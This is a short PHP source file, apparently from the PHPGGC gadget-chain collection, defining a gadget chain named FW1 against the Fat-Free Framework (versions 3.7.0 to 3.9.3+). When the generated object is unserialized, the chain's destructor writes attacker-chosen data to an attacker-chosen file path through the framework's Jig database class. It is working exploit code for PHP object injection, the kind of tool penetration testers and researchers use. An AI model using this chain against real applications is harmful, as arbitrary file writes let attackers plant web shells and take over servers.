<?php

namespace GadgetChain\FatFree;

class FW1 extends \PHPGGC\GadgetChain\FileWrite
{
    public static $version = '3.7.0 <= 3.9.3+';
    public static $vector = '__destruct';
    public static $author = 'Valentin Lobstein (Chocapikk)';
    public static $information = 'The data is written inside a serialized array: a:1:{i:0;s:N:"<data>";}';

    public function generate(array $parameters)
    {
        return new \DB\Jig($parameters['remote_path'], $parameters['data']);
    }
}
